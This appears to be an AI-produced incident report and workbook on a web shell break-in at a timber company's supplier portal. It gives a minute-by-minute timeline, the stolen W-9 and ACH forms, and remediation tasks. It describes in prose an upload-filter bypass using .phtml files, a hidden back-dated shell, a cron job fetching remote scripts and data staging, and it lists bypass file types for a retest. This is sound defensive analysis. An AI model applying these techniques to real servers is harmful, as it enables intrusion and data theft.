# What the AI handed in, as text

[Back to the assignment](README.md). This page was made automatically from the files so that they can be read here. Long files are cut, and layout, formulas and pictures are left out. The originals count.

## supplier\_portal\_incident\_report.docx

[Open the file](output/supplier_portal_incident_report.docx) · Word document, 47 KB

To Lorraine Santiago, Information Security. From Kai Nguyen, Security Testing. Thursday 16 April 2026.  
Based on evidence collected 13 and 14 April. All times Eastern. Confidential.

An outsider broke into web01, the supplier portal server, on Wednesday night, 8 April. Early on Friday 10 April they downloaded **W-9 and ACH forms belonging to 355 suppliers**, and the portal's login table. We found no sign that they reached the ERP, the file servers or the office network.

**How they got in.** They registered as a new supplier and uploaded a program in place of a W-9. The upload page accepted it, and the server ran it.

**What was taken,** Friday 10 April, 1:39 to 1:52 a.m.:

- 627 forms: 308 W-9s, which carry a tax ID, and 319 ACH forms, which carry a bank account number.

- The login table: login name, email and scrambled (hashed) password for 628 suppliers and 14 staff. It holds no tax IDs or bank details.

| **State**      | **Suppliers** | **W-9s, SSN suppliers** | **W-9s, EIN suppliers** | **ACH forms** |
|----------------|---------------|-------------------------|-------------------------|---------------|
| Georgia        | 227           | 92                      | 106                     | 208           |
| Florida        | 108           | 42                      | 48                      | 97            |
| Alabama        | 13            | 6                       | 7                       | 9             |
| South Carolina | 7             | 3                       | 4                       | 5             |
| **Total**      | **355**       | **143**                 | **165**                 | **319**       |

SSN or EIN is what each supplier ticked at registration. The forms themselves have not been checked.

**A second set was packed up but not shown to have left.** On Sunday 12 April the intruder bundled 640 more forms, from 333 suppliers. The bundle is still on the server and no log shows it being downloaded. 273 of those suppliers are not among the 355. Together the two groups are all 628 suppliers who were registered at the time, so 628 is the most this incident could have exposed.

**The main limit on these findings:** our logs start on 1 April, and the weakness had been open since 6 November 2025. We see no trace of an earlier break-in but cannot rule one out from the logs.

**Before the portal comes back.** It is not safe to reconnect web01. The weakness is still open, the intruder's program is on it in two places, and they have the portal's database password. I recommend two steps, Kenneth:

- **First, settlements and load tickets only,** on a rebuilt server with every password reset and uploads and registration switched off. This is the quickest safe way to get loggers and haulers their settlements.

- **Then uploads and registration,** once the upload page is fixed and has passed a retest.

**Needed today:** AP should call suppliers back on a number already on file before changing any bank details. The intruder has what they need to pose as a supplier, and AP is already taking calls about settlements. Dylan should also change the database password now. Section 6 has the full list.

#### 1. How they got in, and why it worked

The intruder took 13 minutes from first visit to running commands.

1.  **22:43 Registered** as "Pine Level Hauling LLC", Jasper FL, supplier number 10629. Anyone can register, and a new account can upload at once.

2.  **22:46 Uploaded a normal PDF** and opened it by its web address. That showed where uploads are kept.

3.  **22:49 An upload was refused.** The logs do not say what it was. A .php file would be refused this way.

4.  **22:50 Uploaded the program as** w9_signed.php.jpg. It was accepted and stored as .jpg. The server sent it back as a picture and did not run it.

5.  **22:53 Uploaded the same program as** w9_signed.phtml. It was accepted as a W-9. When they opened it, the server ran it.

The program is a web shell: a small page that runs any command sent to it, provided the sender has a secret key. Five weaknesses lined up:

| **Weakness**                                                                    | **Detail**                                                                                                                                                          | **Fixed by** |
|---------------------------------------------------------------------------------|---------------------------------------------------------------------------------------------------------------------------------------------------------------------|--------------|
| The upload page blocks known bad file types instead of allowing known good ones | Changed 6 November 2025 (SP-212) so foresters' .jfif, .heic and .jpe photos would upload. .phtml and .phar were left off the blocked list. Apache runs both as PHP. | C1           |
| The page trusts the browser's word for what a file is                           | \$file\['type'\] is supplied by the sender. To pass, the intruder's program must have been labelled as an image or PDF. Nothing looked inside it.                   | C1           |
| Uploads sit inside the website and can run                                      | /uploads is under the web root with no rule against PHP. By the site configuration, anyone with the exact address can also open a stored form without logging in.   | C2, C3       |
| The web server account owns the site's own files                                | www-data can write to the site folders, so the intruder could hide a second copy among the JavaScript files.                                                        | B2           |
| Every form since 2024 is still on the server                                    | AP keys the details into the ERP, but the forms stay. That made 1,267 W-9 and ACH forms available to take.                                                          | C5           |

The upload gap is confirmed. I tested a copy of the live page, away from our network, with a harmless file. It refused .php and accepted .phtml and .phar.

**What held.** The firewall refused every attempt by web01 to call the intruder's server and every attempt to probe the server network. It also gave the first warning: the first refusal was at 23:02 on Wednesday, **more than 26 hours before the theft**. Refusals are reviewed weekly, so nobody saw it until Monday. An alert on this would have been the best chance to stop the loss (B5).

#### 2. What they did, and when

The workbook's Timeline sheet has every step with its log reference.

| **Time**         | **What happened**                                                                                                                                                                       |
|------------------|-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| **Wed 8 April**  |                                                                                                                                                                                         |
| 22:41 to 22:53   | Registers, tests the upload page, gets the program running (section 1). Address 203.0.113.77.                                                                                           |
| 22:54 to 23:00   | Looks around as www-data, the web server account. Reads includes/config.php, which holds the portal_app database password. Searches for a way to administrator rights; nothing follows. |
| 23:02, 23:04     | Tests a connection out to their own server, 192.0.2.214. Refused by the firewall both times.                                                                                            |
| 23:07            | Hides a second copy as assets/js/vendor/jquery.compat.phtml and back-dates it to 2023.                                                                                                  |
| 23:11            | Adds an hourly job to fetch and run a script from their server. It ran 105 times and never got through.                                                                                 |
| **Fri 10 April** |                                                                                                                                                                                         |
| 01:31            | Returns from 198.51.100.23 using the hidden copy and its secret key.                                                                                                                    |
| 01:35 to 01:39   | Logs in to the portal database and copies the login table. **Downloads it at 01:39:41** (53,980 bytes, compressed).                                                                     |
| 01:43 to 01:45   | Packs the 2025 and 2026 W-9 and ACH forms. **Downloads them at 01:45:38** (105,517,861 bytes).                                                                                          |
| 01:52            | Deletes the packages from the server.                                                                                                                                                   |
| 01:55            | Probes 16 addresses in the server network. All refused.                                                                                                                                 |
| **Sun 12 April** |                                                                                                                                                                                         |
| 02:47 to 02:49   | Packs the 2024 W-9 and ACH forms as d2.tgz, checks it, and stops. This is the last we see of them.                                                                                      |
| **Mon 13 April** |                                                                                                                                                                                         |
| 07:10, 07:36     | Peter spots the hourly refusals. Dylan takes web01 off the network.                                                                                                                     |

#### 3. What they took

##### The 627 forms (List A in the workbook)

The intruder deleted the package, so the list is rebuilt. Their command took every W-9 and ACH file in the 2025 and 2026 folders. I applied the same rule to the supplier register as it stood at 01:43:26 on 10 April. That gives 629 files: 627 supplier forms and two copies of the intruder's own program, which had been stored as W-9s.

The size supports this. Sunday's package, which we still have, is 91.37% of the size of the files in it. Friday's download is 91.37% of the size of the 629 files on the list. A cut-off download or a list that was materially wrong would not match like that.

Points for Joyce:

- **The list is not what is on the server today.** Ten W-9 and ACH forms uploaded later on 10 April were not taken. One form that was taken has since been removed by its supplier (10343), and is on the list.

- **Four suppliers who registered after the theft** (10630 to 10633) are not affected.

- **SSN or EIN is what the supplier ticked at registration.** So is the state. I have not compared either with the forms.

- **47 of the 355 lost only an ACH form.** 18 of them use an SSN. They are not in the SSN count of 143, because their W-9 was not in the download. If our ACH form also asks for a tax ID, the counts rise to 161 SSNs and 194 EINs. Please check a blank form.

##### The login table

The intruder took the whole portal_users table: login name, email, supplier number and bcrypt password hash. A hash is not the password, but weak passwords can be worked out from it. Anyone who used the same password elsewhere is exposed there too, and that matters most for the 14 staff. The counts come from one login per supplier (628 genuine suppliers at the time) and the 14 staff logins in Dylan's notes. Nicholas should confirm them against the table.

##### The second set (List B)

d2.tgz holds 640 forms from 2024, belonging to 333 suppliers. It was never copied to a public folder. No web response is large enough to be it, no command moves it, and the firewall shows no outbound connection that could have carried it. 60 of these suppliers are also on List A, 273 are not.

##### Not taken, as far as the logs show

Insurance certificates, settlements and load tickets. The only database commands were a list of tables, a count of logins, and the copy of the login table.

#### 4. Did they get past web01?

**Only into the portal database, using the portal's own password.** Everything else they tried was refused.

| **Where**                                      | **Result**                                                                                                                                            | **Evidence**                                                     |
|------------------------------------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------|
| Portal database on db02 (10.40.5.30)           | **Reached.** Two sessions as portal_app, 10 April 01:35 and 01:37. Read only. That login can also change data in the portal database; no command did. | Audit events 82016 to 82030; firewall sessions 792978 and 793021 |
| db02 itself, and servers 10.40.5.20 to .35     | **Refused.** 48 probes on ports 22, 445 and 3389.                                                                                                     | 48 firewall denials; the command returned nothing                |
| ERP and file servers                           | **No sign of access.** web01 made no allowed connection to the server network except to db02's database.                                              | Firewall export, 1 to 13 April                                   |
| Office network, domain controllers, mail relay | **No sign of access.** Only normal name lookups and mail. Three of the mails were the portal telling AP about the intruder's uploads.                 | Firewall export                                                  |
| Administrator rights on web01                  | **No sign.** Every intruder command ran as www-data. The only administrator activity is routine jobs and Dylan.                                       | Audit log, both rules                                            |
| Intruder's server, 192.0.2.214                 | **Refused.** 106 attempts, none allowed.                                                                                                              | Firewall denials                                                 |

#### 5. What the logs cannot settle

| **Question**                                | **What we know**                                                                                                                                                                                                                                                                          | **What would help**                                                                                                                                                                             |
|---------------------------------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Was anyone in before 1 April?               | The upload gap had been open for almost five months. The register, which keeps a row for every upload, shows one .phtml and no .phar. Eleven site files, login.php among them, last changed together on 17 February 2026 at 17:22. That looks like a release but I have no record of one. | Nicholas: confirm the 17 February release and compare those files with source control. Compare the register with a backup from before 8 April. Peter: search firewall history back to November. |
| Did the Sunday package leave?               | Nothing shows that it did. The web log is our only record of downloads, because the firewall export leaves out traffic from the internet to web01.                                                                                                                                        | Peter: pull inbound sessions for both intruder addresses, with byte counts. This would also confirm Friday's download.                                                                          |
| What exactly was in Friday's download?      | Rebuilt from the register, and the size agrees (section 3). We do not hold the file.                                                                                                                                                                                                      | Try to recover d1.tgz from the disk snapshot.                                                                                                                                                   |
| Was the database changed?                   | No command on web01 changed it. I have not seen db02's own logs.                                                                                                                                                                                                                          | Nicholas: compare logins, suppliers and documents with a backup. Check db02 for other portal_app logins.                                                                                        |
| Have stolen logins been used on the portal? | There are no logins from the intruder's known addresses. The web log does not record which account logs in, so use from another address would not show.                                                                                                                                   | Reset all passwords regardless (B3).                                                                                                                                                            |
| Who was it?                                 | Two addresses and a secret key shared between visits point to one person or group. The addresses may belong to someone else's machine.                                                                                                                                                    | A matter for law enforcement, if Joyce chooses to report it.                                                                                                                                    |

#### 6. What to fix, change and reset

As of Tuesday morning the password changes, the rebuild and the upload fix had not been done. Owners are my suggestion.

##### A. Today, with the portal still down

|     | **Action**                                                                                                                                                                                                                    | **Owner**         | **Done when**                 |
|-----|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|-------------------|-------------------------------|
| A1  | **Change the portal_app password on db02,** or lock the login. Nothing else uses it and the portal is down, so nothing breaks.                                                                                                | Dylan             | Old password fails            |
| A2  | **Call back before changing bank details,** using a number already on file. Review every change made since 10 April, 1:45 a.m.                                                                                                | Kenneth, with AP  | AP confirms; changes reviewed |
| A3  | **Staff: change any password that matches the portal one,** starting with network, email and ERP.                                                                                                                             | Kenneth, Lorraine | All 14 confirm                |
| A4  | **Disable supplier 10629.** Do not approve or pay it. Pull its email address from portal_users for Peter's search.                                                                                                            | Nicholas          | Login refused                 |
| A5  | **Block and search** the three addresses in the Indicators sheet. Pull the inbound sessions (section 5).                                                                                                                      | Peter             | Results sent to Lorraine      |
| A6  | **Preserve evidence.** Keep web01, its snapshot and d2.tgz unchanged. Save db02's MySQL logs and the firewall logs before they roll over. The audit log contains the old database password, so limit who can open the folder. | Dylan, Peter      | Copies on the evidence share  |
| A7  | **Decide what suppliers are told.** They know only that the site is down. They may be using the same password elsewhere.                                                                                                      | Joyce             | Wording agreed                |

##### B. Before settlements and load tickets go back up

|     | **Action**                                                                                                                                                                                                                                                                   | **Owner**       | **Done when**                                               |
|-----|------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|-----------------|-------------------------------------------------------------|
| B1  | **Build a new web01 from a clean install,** beside the old one. Do not clean and reuse the old one. Deleting jquery.compat.phtml alone would leave a working copy at uploads/2026/04/10629_w9_1775703201.phtml. Take site code from source control, not from the old server. | Dylan, Nicholas | Files match source; no .phtml or .phar; no www-data crontab |
| B2  | **Make the site code read-only to www-data.** Owner root. No scheduled jobs for www-data beyond /etc/cron.d/portal.                                                                                                                                                          | Dylan           | www-data cannot write to the site                           |
| B3  | **Reset every portal login,** suppliers and staff, and end all sessions. Use reset links to the email on file, after the check for database changes.                                                                                                                         | Nicholas        | No old password works                                       |
| B4  | **New portal_app password,** limited to the tables and rights the portal needs, and accepted only from web01.                                                                                                                                                                | Nicholas, Dylan | Login from another host fails                               |
| B5  | **Alert on any refused connection from web01,** day or night. Keep the outbound block as it is.                                                                                                                                                                              | Peter           | Test refusal raises an alert                                |
| B6  | **Switch off uploads, document removal and registration.** Keep stored forms off the new server.                                                                                                                                                                             | Nicholas        | Pages return an error; /uploads is empty                    |
| B7  | **Retest** B1 to B6 from outside.                                                                                                                                                                                                                                            | Kai             | Passed in writing                                           |

##### C. Before uploads and registration go back on

|     | **Action**                                                                                                                                                                                                             | **Owner**       | **Done when**                                                 |
|-----|------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|-----------------|---------------------------------------------------------------|
| C1  | **Fix the upload page** (Appendix A). Decide the type from the file's contents, accept only PDF and photos, and have the server choose the file ending. Phone photos still work.                                       | Nicholas        | Retest C6                                                     |
| C2  | **Store forms outside the website** and serve them through a page that checks the login and that the form belongs to that supplier or the user is AP staff. Review, documents and removal pages need the new location. | Nicholas        | Direct address fails; one supplier cannot open another's form |
| C3  | **Tell Apache to refuse everything under** /uploads as a second barrier (Appendix A).                                                                                                                                  | Dylan           | Any /uploads address returns 403                              |
| C4  | **Move only genuine documents.** Leave out 10629's three files. Check the real type of the other 1,850.                                                                                                                | Dylan           | Every file is a PDF or photo                                  |
| C5  | **Stop keeping forms on the portal.** Move each one to restricted storage once AP has keyed it. Joyce to set how long forms are kept and any legal hold.                                                               | Nicholas, Joyce | Forms leave the portal after keying                           |
| C6  | **Retest uploads:** .php, .phtml, .phar, .PHTML, .php.jpg, a program labelled as an image, a photo with code inside, and real .jfif, .jpe, .heic, .png and .pdf files.                                                 | Kai             | Programs refused or harmless; photos accepted                 |

##### D. Soon after

- Send web and audit logs off the server and keep them at least 90 days. Twelve days is why section 5 has a gap. (Dylan)

- Record the account name at login. (Nicholas)

- Limit the staff pages under /admin to the office network, and add a second login step for staff. (Peter, Nicholas)

- Have a second person review changes to upload, login or access code before release. (Nicholas, Kai)

#### Appendix A. Upload fix, for Nicholas and Dylan

**upload_document.php.** Replace \$okMime and \$blocked with this. Set the path to suit, outside /var/www/portal.

[TABLE]

Replace the extension and type checks with this, and keep the size check.

[TABLE]

Use DOC_STORE in place of \_\_DIR\_\_ in the mkdir, move_uploaded_file and pdfinfo lines. Name the file with a random value instead of the time, so it cannot be guessed:

[TABLE]

stored_path keeps its present form, so existing register rows still work once the files are moved under DOC_STORE.

**suppliers.conf.** Add inside the VirtualHost:

[TABLE]

**Tested:** the upload changes, on PHP 8.3 in an isolated copy with stand-ins for login and database. PHP code named .php, .phtml, .phar and .php.jpg was refused. Real .jfif, .jpe, .png and .pdf files and a minimal .heic sample were accepted. A photo with code hidden inside was accepted but stored as .jpg. **Not tested:** the Apache lines, the live site, and real phone .heic files.

#### Appendix B. Evidence and method

- All seven files match the SHA-256 values in Dylan's notes.

- Times were converted to Eastern: audit log from epoch, firewall from UTC. Web requests, audit commands and firewall sessions then line up to the second.

- The web log does not record what was sent to the intruder's program. The commands come from the audit log, which records everything www-data ran. All 27 commands sent to the program have a matching audit entry.

- The disk and memory snapshot, db02's logs and the contents of d2.tgz were not in the folder, so I have not examined them. The 640-file count is Dylan's, and the register gives the same number.

- The 236 failed logins from 192.0.2.88 on 5 April, the monthly scanner and routine internet scanning were checked and set aside. None connects to this intrusion.

## supplier\_portal\_incident\_workbook.xlsx

[Open the file](output/supplier_portal_incident_workbook.xlsx) · Excel workbook, 51 KB

**Sheet: Timeline**

| Timeline, all times Eastern (EDT, UTC-4; entries before 8 March 2026 are EST) |   |   |   |   |   |   |
|---|---|---|---|---|---|---|
| Shaded rows are the two confirmed downloads. References: "line" is the line number in suppliers\_access.log, "event" the audit event number, "session" the firewall session\_id, "doc" the doc\_id in the register. |   |   |   |   |   |   |
| Date and time (ET) | Stage | What happened | Address or route | Log or file | Where in it | Logged or worked out |
| 2025-11-06 16:12 | Background | Upload page changed (SP-212). The list of allowed file types was replaced by a list of blocked ones. .phtml was not on it. The opening the intruder used dates from here. |   | web01\_filelist.csv<br>upload\_document.php | upload\_document.php modified time; SP-212 note in the page header | Logged |
| 2026-02-17 17:22 | Background | 11 site files, login.php and register.php among them, last changed together. Looks like a release. Nicholas to confirm. |   | web01\_filelist.csv | modified times | To be confirmed |
| 2026-04-01 | Background | Earliest web and audit logs still held. Nothing before this can be checked in those logs. |   | web01\_collection\_notes.txt | "About the files" | Logged |
| 2026-04-05 03:14 | Not linked | Password guessing against the login page: 236 tries from one address, ending 03:25:59. None succeeded. Nothing ties it to this intruder. | 192.0.2.88 | suppliers\_access.log | 236 entries, all answered 200 (a successful login is answered 302) | Logged |
| 2026-04-08 22:41 | Getting in | First visit. Opens the home page, then robots.txt (22:41:30), then tries to list /uploads/ and is refused (22:41:52). | 203.0.113.77 | suppliers\_access.log | lines 4898-4905 | Logged |
| 2026-04-08 22:43 | Getting in | Registers as a new supplier, "Pine Level Hauling LLC", Jasper FL. Given number 10629. The account works at once, as Pending. | 203.0.113.77 | suppliers\_access.log<br>portal\_supplier\_register.xlsx | line 4907; vendors row 10629 | Logged |
| 2026-04-08 22:46 | Getting in | Uploads an ordinary PDF as an insurance certificate, then opens it by its web address (22:47:05). That shows them where uploads are kept. | 203.0.113.77 | suppliers\_access.log<br>portal\_supplier\_register.xlsx | lines 4911, 4913; doc 6845 | Logged |
| 2026-04-08 22:49 | Getting in | An upload is refused. The logs do not keep the file name or the reason. A blocked extension such as .php would be refused this way. | 203.0.113.77 | suppliers\_access.log<br>upload\_document.php | line 4914 (answered 200, not 302; no register row) | Reason inferred |
| 2026-04-08 22:50 | Getting in | Uploads the program as "w9\_signed.php.jpg". Accepted as a W-9 and stored as .jpg. When opened (22:51:24) the server sends back its 244 bytes as a picture and does not run it. | 203.0.113.77 | suppliers\_access.log<br>portal\_supplier\_register.xlsx<br>web01\_filelist.csv | lines 4915, 4917; doc 6846 | Logged |
| 2026-04-08 22:53 | Getting in | Uploads the same program as "w9\_signed.phtml". Accepted as a W-9 and stored with the .phtml ending. | 203.0.113.77 | suppliers\_access.log<br>portal\_supplier\_register.xlsx<br>web01\_filelist.csv | line 4918; doc 6847 | Logged |
| 2026-04-08 22:53 | Getting in | Opens the .phtml file. The reply is empty, not the 244 bytes of the file, so the server ran it as a program. The intruder is in. | 203.0.113.77 | suppliers\_access.log | line 4920 | Logged |
| 2026-04-08 22:54 | Looking around | First command, "id". Commands run as www-data, the web server account, not as administrator. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81696-81697; line 4921 | Logged |
| 2026-04-08 22:54 | Looking around | Asks for the system version and host name. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81699-81703; line 4922 | Logged |
| 2026-04-08 22:55 | Looking around | Lists the portal folder and its includes folder. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81706-81709; line 4923 | Logged |
| 2026-04-08 22:56 | Looking around | Reads includes/config.php, which holds the portal\_app database password and the mail relay address. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81710-81713; line 4924 | Logged |
| 2026-04-08 22:58 | Looking around | Reads /etc/passwd, the list of accounts on the server. It holds no passwords. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81717-81719; line 4925 | Logged |
| 2026-04-08 23:00 | Looking around | Searches for programs that could give administrator rights. No attempt to use one follows. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81723-81726; line 4926 | Logged |
| 2026-04-08 23:02 | Blocked | Tests a connection out to their own server on port 443. Firewall refuses it. This is the first refusal of the incident. | web01 to 192.0.2.214:443 | web01\_audit.log<br>fw\_web01\_sessions.csv | events 81727-81728; session 743506 | Logged |
| 2026-04-08 23:04 | Blocked | Tests port 8080. Firewall refuses it. | web01 to 192.0.2.214:8080 | web01\_audit.log<br>fw\_web01\_sessions.csv | events 81732-81735; session 744375 | Logged |
| 2026-04-08 23:07 | Digging in | Copies the program to assets/js/vendor/jquery.compat.phtml, named to look like part of the site. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81737-81739; line 4929 | Logged |
| 2026-04-08 23:07 | Digging in | Back-dates the copy to 28 August 2023 to match the file beside it. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log<br>web01\_filelist.csv | events 81741-81744; line 4930; file shows modified 2023, changed 8 Apr 23:07:49 | Logged |
| 2026-04-08 23:11 | Digging in | Adds a scheduled job for www-data: at 41 minutes past every hour, fetch a script from the intruder's server and run it. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log<br>web01\_filelist.csv | events 81746-81753; line 4931 | Logged |
| 2026-04-08 23:11 | Digging in | Checks the job is in place. Last request from this address. | 203.0.113.77 | web01\_audit.log<br>suppliers\_access.log | events 81756-81757; line 4932 | Logged |
| 2026-04-08 23:41 | Blocked | Scheduled job runs for the first time. Firewall refuses the connection, so there is no script to run. Repeats hourly. | web01 to 192.0.2.214:443 | web01\_audit.log<br>fw\_web01\_sessions.csv | first of 105 runs; session 745484 | Logged |
| 2026-04-10 01:31 | Theft | Intruder returns from a different address and uses the hidden copy. It answers only to a secret value, so this is the same person or someone they gave it to. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82005-82007; line 5507 | Link inferred |
| 2026-04-10 01:31 | Theft | Lists the uploads folders, then checks the size of 2024, 2025 and 2026 (01:33:02). | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82010-82015; lines 5508-5509 | Logged |
| 2026-04-10 01:35 | Theft | Logs in to the portal database on db02 as portal\_app (password left out here). Lists the tables and counts the portal logins. | web01 to 10.40.5.30:3306 | web01\_audit.log<br>suppliers\_access.log<br>fw\_web01\_sessions.csv | events 82016-82020; line 5510; session 792978 | Logged |
| 2026-04-10 01:37 | Theft | Makes a hidden working folder, /tmp/.cache-7f. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82021-82025; line 5511 | Logged |
| 2026-04-10 01:37 | Theft | Copies the whole portal\_users table (login names, emails, supplier numbers, password hashes) to u.sql. 140,513 bytes come back from db02. | web01 to 10.40.5.30:3306 | web01\_audit.log<br>suppliers\_access.log<br>fw\_web01\_sessions.csv | events 82029-82030; line 5512; session 793021 | Logged |
| 2026-04-10 01:39 | Theft | Compresses the table into the public images folder as hero\_old.map. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82034-82036; line 5513 | Logged |
| 2026-04-10 01:39 | TAKEN | Downloads hero\_old.map, the portal login table. 53,980 bytes. | 198.51.100.23 | suppliers\_access.log | line 5514 | Logged |
| 2026-04-10 01:43 | Theft | Packs every W-9 and ACH form in uploads/2025 and uploads/2026 into d1.tgz. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82042-82049; line 5515 | Logged |
| 2026-04-10 01:44 | Theft | Checks the working folder. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82053-82056; line 5516 | Logged |
| 2026-04-10 01:45 | Theft | Copies the package into the public images folder as hero\_old.dat. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82058-82059; line 5517 | Logged |
| 2026-04-10 01:45 | TAKEN | Downloads hero\_old.dat, the W-9 and ACH forms of 355 suppliers. 105,517,861 bytes. | 198.51.100.23 | suppliers\_access.log<br>portal\_supplier\_register.xlsx | line 5518; contents rebuilt from the register | Contents worked out |
| 2026-04-10 01:52 | Covering up | Deletes hero\_old.map, hero\_old.dat, d1.tgz and u.sql. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82063-82066; line 5519 | Logged |
| 2026-04-10 01:55 | Blocked | Tries 16 server addresses (10.40.5.20 to .35) on ports 22, 445 and 3389. Firewall refuses all 48 by 01:56:17. | web01 to 10.40.5.20-35 | web01\_audit.log<br>suppliers\_access.log<br>fw\_web01\_sessions.csv | events from 82070; line 5520; 48 refused sessions | Logged |
| 2026-04-10 14:24 | Background | Supplier 10343 removes an old ACH form from the portal. It had been taken 12 hours earlier, so it is on List A even though it is no longer on the server. | 24.206.78.131 | suppliers\_access.log<br>portal\_supplier\_register.xlsx | line 5913; doc 5853 | Logged |
| 2026-04-12 02:47 | Second set | Intruder returns and checks the working folder. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82693-82697; line 6384 | Logged |
| 2026-04-12 02:48 | Second set | Packs every W-9 and ACH form in uploads/2024 into d2.tgz. 640 files, 115,975,813 bytes, finished 02:48:37. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log<br>web01\_filelist.csv<br>web01\_collection\_notes.txt | events 82699-82708; line 6385 | Logged |
| 2026-04-12 02:49 | Second set | Checks the folder. Last request from the intruder in the logs. d2.tgz is never moved to a public folder and no download of it appears. | 198.51.100.23 | web01\_audit.log<br>suppliers\_access.log | events 82710-82712; line 6386 | Logged |
| 2026-04-13 06:41 | Blocked | Last hourly call-out the firewall saw. 104 from the scheduled job since Wednesday night, all refused. | web01 to 192.0.2.214:443 | fw\_web01\_sessions.csv | last refused session | Logged |
| 2026-04-13 07:10 | Response | Peter Riley finds the hourly refusals in the weekly firewall review. |   | web01\_collection\_notes.txt | 07:10 entry | Logged |
| 2026-04-13 07:36 | Response | Dylan Carter shuts web01's switch port. Portal down. |   | web01\_collection\_notes.txt | 07:36 entry | Logged |
| 2026-04-13 07:41 | Response | Scheduled job runs once more with the network off (105th run). No firewall entry. | web01 | web01\_audit.log | last www-data curl event | Logged |
| 2026-04-13 08:02 | Response | Dylan logs in at the console. Finds jquery.compat.phtml and the scheduled job. Changes nothing. | console | web01\_audit.log<br>web01\_collection\_notes.txt | event 82972; 08:02 entry | Logged |
| 2026-04-13 08:06 | Response | Dylan starts copying logs. | console | web01\_audit.log<br>web01\_collection\_notes.txt | event 82987; 08:06 entry | Logged |
| 2026-04-13 08:31 | Response | File listing taken. |   | web01\_collection\_notes.txt | 08:31 entry | Logged |
| 2026-04-13 09:20 | Response | Snapshot of disk and memory saved. |   | web01\_collection\_notes.txt | 09:20 entry | Logged |
| 2026-04-13 10:05 | Response | Nicholas Valdez exports the supplier register. |   | web01\_collection\_notes.txt | SHA-256 list | Logged |

**Sheet: Suppliers**

| Suppliers whose W-9 or ACH forms were handled by the intruder |   |   |   |   |   |   |   |   |   |
|---|---|---|---|---|---|---|---|---|---|
| List A: forms downloaded Friday 10 April 2026, 01:45. List B: forms packed up Sunday 12 April, 02:48, that we cannot show left. State and SSN/EIN are what the supplier gave at registration. Tax IDs appear on W-9s; bank account numbers appear on ACH forms. |   |   |   |   |   |   |   |   |   |
| Go to List A | Go to List B |   |   |   |   |   |   |   |   |
| List A totals by state: forms taken |   |   |   |   |   |   |   |   |   |
| State | Suppliers | Suppliers using SSN | Suppliers using EIN | W-9 and ACH | W-9 only | ACH only | W-9s with SSN | W-9s with EIN | ACH forms |
| GA | 227 | 102 | 125 | 179 | 19 | 29 | 92 | 106 | 208 |
| FL | 108 | 50 | 58 | 79 | 11 | 18 | 42 | 48 | 97 |
| AL | 13 | 6 | 7 | 9 | 4 | 0 | 6 | 7 | 9 |
| SC | 7 | 3 | 4 | 5 | 2 | 0 | 3 | 4 | 5 |
| Total | 355 | 161 | 194 | 272 | 36 | 47 | 143 | 165 | 319 |
| List B totals by state: forms packed up, not shown to have left |   |   |   |   |   |   |   |   |   |
| State | Suppliers | Not on List A | Also on List A | W-9 and ACH | W-9 only | ACH only | W-9s with SSN | W-9s with EIN | ACH forms |
| GA | 216 | 180 | 36 | 198 | 18 | 0 | 103 | 113 | 198 |
| FL | 91 | 71 | 20 | 86 | 4 | 1 | 48 | 42 | 87 |
| AL | 16 | 14 | 2 | 13 | 2 | 1 | 10 | 5 | 14 |
| SC | 10 | 8 | 2 | 10 | 0 | 0 | 7 | 3 | 10 |
| Total | 333 | 273 | 60 | 307 | 24 | 2 | 168 | 163 | 309 |
| Suppliers on either list, counted once: 628. That is every genuine supplier registered before the theft. |   |   |   |   |   |   |   |   |   |
| List A: forms taken |   |   |   |   |   |   |   |   |   |
| Supplier no. | Supplier name | State | Forms | SSN or EIN | Document IDs | Note |   |   |   |
| 10010 | Paulk Road &amp; Culvert LLC | FL | ACH only | EIN | 6282 | W-9 is in List B. |   |   |   |
| 10013 | Browning &amp; Sons Road &amp; Culvert LLC | GA | W-9 only | EIN | 5938 | ACH form is in List B. |   |   |   |
| 10015 | Swilley &amp; Sons Logging LLC | GA | ACH only | EIN | 6495 | W-9 is in List B. |   |   |   |
| 10019 | Eunice J. Hutto | SC | W-9 only | SSN | 6578 | ACH form is in List B. |   |   |   |
| 10020 | Harold Wetherington dba Mule Creek Timber | GA | ACH only | SSN | 6359 | W-9 is in List B. |   |   |   |
| 10027 | Yarbrough &amp; Sons Timber LLC | GA | ACH only | EIN | 6343 | W-9 is in List B. |   |   |   |
| 10029 | Corbitt Family Trust | FL | ACH only | EIN | 6367 | W-9 is in List B. |   |   |   |
| 10033 | Hunter Hiers dba Hiers &amp; Sons Forestry Services | FL | W-9 only | SSN | 6033 | ACH form is in List B. |   |   |   |
| 10037 | Bobby Zeigler dba B&amp;D Wood Residuals | FL | ACH only | EIN | 6716 | W-9 is in List B. |   |   |   |
| 10044 | Brantley Trucking Inc | GA | ACH only | EIN | 6764 | W-9 is in List B. |   |   |   |
